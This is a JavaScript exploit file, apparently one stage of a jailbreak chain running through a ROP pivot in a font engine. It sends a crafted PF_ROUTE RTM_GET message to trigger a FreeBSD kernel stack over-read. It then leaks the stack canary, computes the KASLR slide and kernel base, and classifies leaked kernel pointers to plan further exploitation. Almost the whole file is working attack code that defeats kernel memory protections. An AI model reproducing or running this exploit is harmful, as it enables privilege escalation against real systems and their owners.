function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

//#region RTM_GET stack over-read (Finding 12 / FreeBSD-SA-26:05.route)
//
// Unprivileged PF_ROUTE RTM_GET. RTA_AUTHOR (slot 6) is echoed verbatim from the
// request into the reply: route_output rebuilds only rti_info[0..3] and touches
// [4]/[5]/[7] solely when RTA_IFP|RTA_IFA is requested, so [6] keeps our pointer.
// For an AF_INET6 sockaddr rtsock_msg_buffer copies only 0x1c bytes into a
// 128-byte stack buffer, then bcopy's SA_SIZE(sa_len) bytes out of it. sa_len=0xff
// -> SA_SIZE=0x100 -> 128 bytes of adjacent kernel stack (canary at +0x80, then a
// saved return into kernel text, then heap pointers) land in the AUTHOR sockaddr.
//
// native_syscall cannot run from a JS helper (its stack capture is depth-sensitive
// and only lands cleanly in the capture passes), so the syscalls run as a returned
// ROP plan via the proven pivot. socket()'s fd is patched into write()/recvfrom()
// by build_call_sequence (fd forwarding). poc_main then reads the reply straight
// out of the stage with stage_view (no native call needed).
const AF_ROUTE = 17;
const SOCK_RAW = 3;
const RTM_VERSION = 5;
const RTM_GET = 4;
const RTA_DST = 0x1;
const RTA_GENMASK = 0x8;
const RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98; // sizeof(struct rt_msghdr)
const RTM_SEQ_MAGIC = 0x13371337;
const MSG_DONTWAIT = 0x80;
// SOL_SOCKET (0xffff) is defined in core.js.
const SO_USELOOPBACK = 0x40; // route_output only replies to the sender when this is set
const SYS_WRITE = 0x4;
const SYS_RECVFROM = 0x1d;
const SYS_SETSOCKOPT = 0x69;
const SYS_SOCKET = 0x61;
const SYS_NANOSLEEP = 0xf0;

// KASLR anchor. rtsock_msg_buffer pushes r15 (= &__stack_chk_guard, loaded by
// route_output) which lands at author+0xa8 in the over-read. The guard global's
// unslid address is fixed across 14.0x/14.1x, so slide = leaked_r15 - GUARD_UNSLID
// and it must be 64KB-aligned. Text base = TEXT_BASE_UNSLID + slide.
const GUARD_UNSLID = 0xffffffff83b5c310n;
const TEXT_BASE_UNSLID = 0xffffffff80210000n;

// Result slots (RESULT_OFF + index*8): 0 getpid, 1 socket, 2 setsockopt, 3 write,
// 4 nanosleep, 5 recvfrom.
const SLOT_SOCKET = 1;
const SLOT_SETSOCKOPT = 2;
const SLOT_WRITE = 3;
const SLOT_RECV = 5;

let leak_state = null;
let leaked_canary = null; // set once the over-read yields a validated __stack_chk_guard

function build_rtm_get() {
  // The kernel builds the reply in place in the request buffer (no realloc for
  // small messages). The reply write reaches ~0x1e0, so the echoed AUTHOR sockaddr
  // must sit beyond that or its sa_len gets clobbered by the GATEWAY write before
  // slot 6 is emitted. A large RTA_GENMASK sockaddr (slot 3: not family-checked,
  // unused by the GET lookup, zeroed in the reply) pads AUTHOR out to 0x1a8.
  const dst_off = RTM_HDR; // 0x98
  const genmask_off = dst_off + 0x10; // 0xa8
  const author_off = genmask_off + 0x100; // 0x1a8, past the reply write extent
  const author_len = 0xff;
  const msglen = author_off + 0x100; // 0x2a8

  const msg = malloc(msglen);

  // rt_msghdr
  write16(msg + 0x00, msglen); // rtm_msglen (must equal the write length)
  write8(msg + 0x02, RTM_VERSION);
  write8(msg + 0x03, RTM_GET);
  write16(msg + 0x04, 0); // rtm_index
  write32(msg + 0x08, 0); // rtm_flags
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR); // rtm_addrs = 0x49
  write32(msg + 0x14, RTM_SEQ_MAGIC); // rtm_seq

  // DST: sockaddr_in 127.0.0.1 (resolves via the 127/8 route -> reply is built)
  write8(msg + dst_off + 0x00, 0x10); // sin_len
  write8(msg + dst_off + 0x01, AF_INET); // sin_family = 2
  write32(msg + dst_off + 0x04, 0x0100007f); // sin_addr = 127.0.0.1

  // GENMASK pad: oversized, family irrelevant; just consumes request space.
  write8(msg + genmask_off + 0x00, 0xff); // sa_len (SA_SIZE -> 0x100)

  // AUTHOR: sockaddr_in6 :: with oversized sa_len. First 0x1c bytes are a valid
  // sockaddr_in6 so sa6_recoverscope succeeds and sources the over-read from the
  // stack buffer; the declared 0xff forces SA_SIZE(0xff)=0x100 to be copied out.
  write8(msg + author_off + 0x00, author_len); // sin6_len = 0xff
  write8(msg + author_off + 0x01, AF_INET6); // sin6_family = 0x1c
  // sin6_port / flowinfo / addr(::) / scope_id all left zero.

  return { msg, msglen };
}
//#endregion

function poc_run() {
  const backing = native_context.stage.backing;
  const { msg, msglen } = build_rtm_get();
  const reply_cap = 0x800;
  const reply = malloc(reply_cap);
  const one = malloc(4);
  write32(one, 1);
  const ts = malloc(0x10); // timespec: 10ms, lets the route netisr deliver the reply
  write64(ts + 0, 0);
  write64(ts + 8, 10000000);

  leak_state = {
    backing,
    reply_off: reply - backing,
    reply_cap,
    msglen,
  };

  // socket(PF_ROUTE, SOCK_RAW, 0) -> fd forwarded into every later call.
  const sock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]);
  sock.socket = true;
  // setsockopt(fd, SOL_SOCKET, SO_USELOOPBACK, &1, 4): required or route_output
  // frees the RTM_GET reply instead of delivering it back to us.
  const opt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  opt.fd = true;
  // write(fd, msg, msglen).
  const wr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  wr.fd = true;
  // nanosleep(10ms): route_output dispatches the reply via the netisr queue
  // (asynchronous), so give that thread time before we read.
  const nap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  // recvfrom(fd, reply, cap, MSG_DONTWAIT, 0, 0); non-blocking so a missing reply
  // cannot hang the kernel thread (and the font engine) inside the pivot.
  const rd = poc_syscall(SYS_RECVFROM, [0, reply, reply_cap, MSG_DONTWAIT, 0, 0]);
  rd.fd = true;

  return [sock, opt, wr, nap, rd];
}

function beacon_hex(tag, bytes, off, len) {
  const end = Math.min(off + len, bytes.length);
  let s = '';
  for (let i = off; i < end; i++) s += bytes[i].toString(16).padStart(2, '0');
  beacon(tag, `off=0x${off.toString(16)}|len=${end - off}|${s}`);
  flush_beacons();
}

// Runs post-pivot from boot.js (stage still live). Pure stage_view reads — the ROP
// plan already ran the syscalls and the kernel wrote the reply into our stage buf.
function poc_main() {
  if (!leak_state) {
    beacon('POC', 'leak_state missing');
    flush_beacons();
    return;
  }
  const s = leak_state;
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const fd = slot(SLOT_SOCKET);
  const opt = slot(SLOT_SETSOCKOPT);
  const wrote = slot(SLOT_WRITE);
  const got = slot(SLOT_RECV);

  beacon('POC', `fd=${fd} setsockopt=${opt} write=${wrote} recv=${got} (want write=0x${s.msglen.toString(16)})`);
  flush_beacons();
  if (got <= 0) {
    // got<0 is -errno (e.g. -35 EAGAIN: reply not queued; -38 ENOTSUP: no PF_ROUTE).
    return;
  }

  const len = Math.min(got, s.reply_cap);
  const bytes = new Uint8Array(len);
  for (let i = 0; i < len; i++) bytes[i] = stage_view.getUint8(s.reply_off + i);

  const type = bytes[0x03];
  const errno = stage_view.getInt32(s.reply_off + 0x18, true);
  const addrs = stage_view.getInt32(s.reply_off + 0x0c, true);
  beacon('POC', `reply len=${len} type=${type} errno=${errno} addrs=0x${(addrs >>> 0).toString(16)}`);
  flush_beacons();

  // Locate the echoed AUTHOR sockaddr: starts with sa_len=0xff, family=0x1c.
  let author = -1;
  for (let i = RTM_HDR; i + 1 < len; i++) {
    if (bytes[i] === 0xff && bytes[i + 1] === 0x1c) {
      author = i;
      break;
    }
  }
  if (author < 0) {
    beacon('POC', 'AUTHOR sockaddr not found (over-read may not have fired)');
    flush_beacons();
  } else {
    // +0x00..0x1b: our sockaddr_in6; +0x1c..0xff: leaked kernel stack.
    const hexq = (o) => {
      let s = '';
      for (let k = 7; k >= 0; k--) s += (bytes[o + k] | 0).toString(16).padStart(2, '0');
      return s;
    };
    const nonzero = (o) => {
      for (let k = 0; k < 8; k++) if (bytes[o + k] !== 0) return true;
      return false;
    };
    const is_kptr = (o) => bytes[o + 7] === 0xff && bytes[o + 6] >= 0xf8; // 0xfffff8.. and up

    // rtsock_msg_buffer's own stack guard (local_38) sits at local_b8+0x80, i.e.
    // author+0x80. FreeBSD uses one global __stack_chk_guard for every frame, so a
    // second frame's copy lands at author+0x20 and must match — that is the check.
    const g = author + 0x80;
    const g2 = author + 0x20;
    if (g + 8 <= len) {
      const canary = hexq(g);
      const match = g2 + 8 <= len && hexq(g2) === canary;
      const clean = nonzero(g) && !is_kptr(g);
      if (clean && match) {
        leaked_canary = '0x' + canary;
        globalThis.LEAKED_CANARY = leaked_canary;
      }
      beacon('CANARY', `value=0x${canary}|clean=${clean ? 1 : 0}|frame2match=${match ? 1 : 0}|usable=${clean && match ? 1 : 0}`);
      flush_beacons();
    }

    // FULL CLASSIFIER (the point of this variant): the stock KPTR scan only matched
    // 0xffffffff8.. (text/data image) and MISSED DMAP (0xffff8..) and kernel-map/heap
    // (0xfffffe..) pointers. Classify every aligned qword across the WHOLE reply by VA
    // range. A DMAP ptr revives plan #21 (compute comm-area 0xc80004000 kernel VA =
    // DMAP_base + known phys = the linchpin). A KVA/heap ptr is a heap anchor.
    const classify = (V) => {
      if (V >= 0xffffffff80000000n) return 'IMAGE';            // kernel text/data (KASLR)
      if (V >= 0xfffffe0000000000n) return 'KVA';              // kernel map: heap/stack/UMA
      if (V >= 0xffff800000000000n) return 'DMAP';             // direct physical map
      return null;
    };
    const readq = (o) => {
      let v = 0n;
      for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(bytes[o + k] | 0);
      return v;
    };
    let nImage = 0, nKva = 0, nDmap = 0, dmapMin = null, kvaMin = null;
    for (let o = 0; o + 8 <= len; o += 8) {
      const V = readq(o);
      const c = classify(V);
      if (!c) continue;
      const region = (o >= author && o < author + 0x100) ? 'auth' : 'reply';
      if (c === 'IMAGE') { nImage++; }
      else if (c === 'KVA') { nKva++; if (kvaMin === null || V < kvaMin) kvaMin = V; beacon('CLS', `KVA @0x${o.toString(16)}(${region})=0x${V.toString(16)}`); }
      else if (c === 'DMAP') { nDmap++; if (dmapMin === null || V < dmapMin) dmapMin = V; beacon('CLS', `DMAP @0x${o.toString(16)}(${region})=0x${V.toString(16)}`); }
    }
    flush_beacons();
    beacon('CLS', `counts image=${nImage} kva=${nKva} dmap=${nDmap}`);
    if (dmapMin !== null) {
      // DMAP randomized 1GiB-granular (sel_lo<<30); if the pointed object is low-phys
      // (<1GiB) then V & ~(1GiB-1) == DMAP_base. Report the candidate for plan #21.
      const dbase = dmapMin & ~((1n << 30n) - 1n);
      beacon('CLS', `DMAP_BASE_CANDIDATE=0x${dbase.toString(16)} (from lowest DMAP ptr, assumes target phys<1GiB; verify vs comm-area compute)`);
    }
    flush_beacons();
    let v;
    if (nDmap > 0) v = `DMAP ptr PRESENT in F12 leak — plan #21 (computed comm-area kernel VA) REVIVED. Next: pin the leaked DMAP ptr's object/phys to fix DMAP_base, then comm VA = DMAP_base + phys(0xc80004000) = LINCHPIN.`;
    else if (nKva > 0) v = `no DMAP but KVA/heap ptr(s) present — heap anchor available; DMAP route still blocked. Assess whether any KVA ptr targets a controllable object.`;
    else v = `only IMAGE ptrs in leak — no DMAP/heap anchor. Plan #21 stays blocked; redirect to uninit-copyout hunt.`;
    beacon('CLS', `VERDICT ${v}`);
    flush_beacons();

    // rtsock_msg_buffer frame: buffer = rbp-0xb0 (= author); saved r15 (&guard) at
    // rbp-0x08 = author+0xa8, saved return at rbp+8 = author+0xb8.
    if (author + 0xb8 + 8 <= len) {
      beacon('RETADDR', `fw=${FW_VERSION}|value=0x${hexq(author + 0xb8)}`);
      flush_beacons();
    }
    if (author + 0xa8 + 8 <= len) {
      const r15 = BigInt('0x' + hexq(author + 0xa8));
      const slide = r15 - GUARD_UNSLID;
      const aligned = (slide & 0xffffn) === 0n && slide > 0n;
      if (aligned) {
        globalThis.KERNEL_SLIDE = slide;
        globalThis.KERNEL_BASE = TEXT_BASE_UNSLID + slide;
      }
      beacon('KBASE', `slide=0x${slide.toString(16)}|base=0x${(TEXT_BASE_UNSLID + slide).toString(16)}|aligned=${aligned ? 1 : 0}`);
      flush_beacons();
    }

    for (let o = 0; o < 0x100 && author + o < len; o += 0x20) beacon_hex('LEAK_AUTHOR', bytes, author + o, 0x20);
  }
}
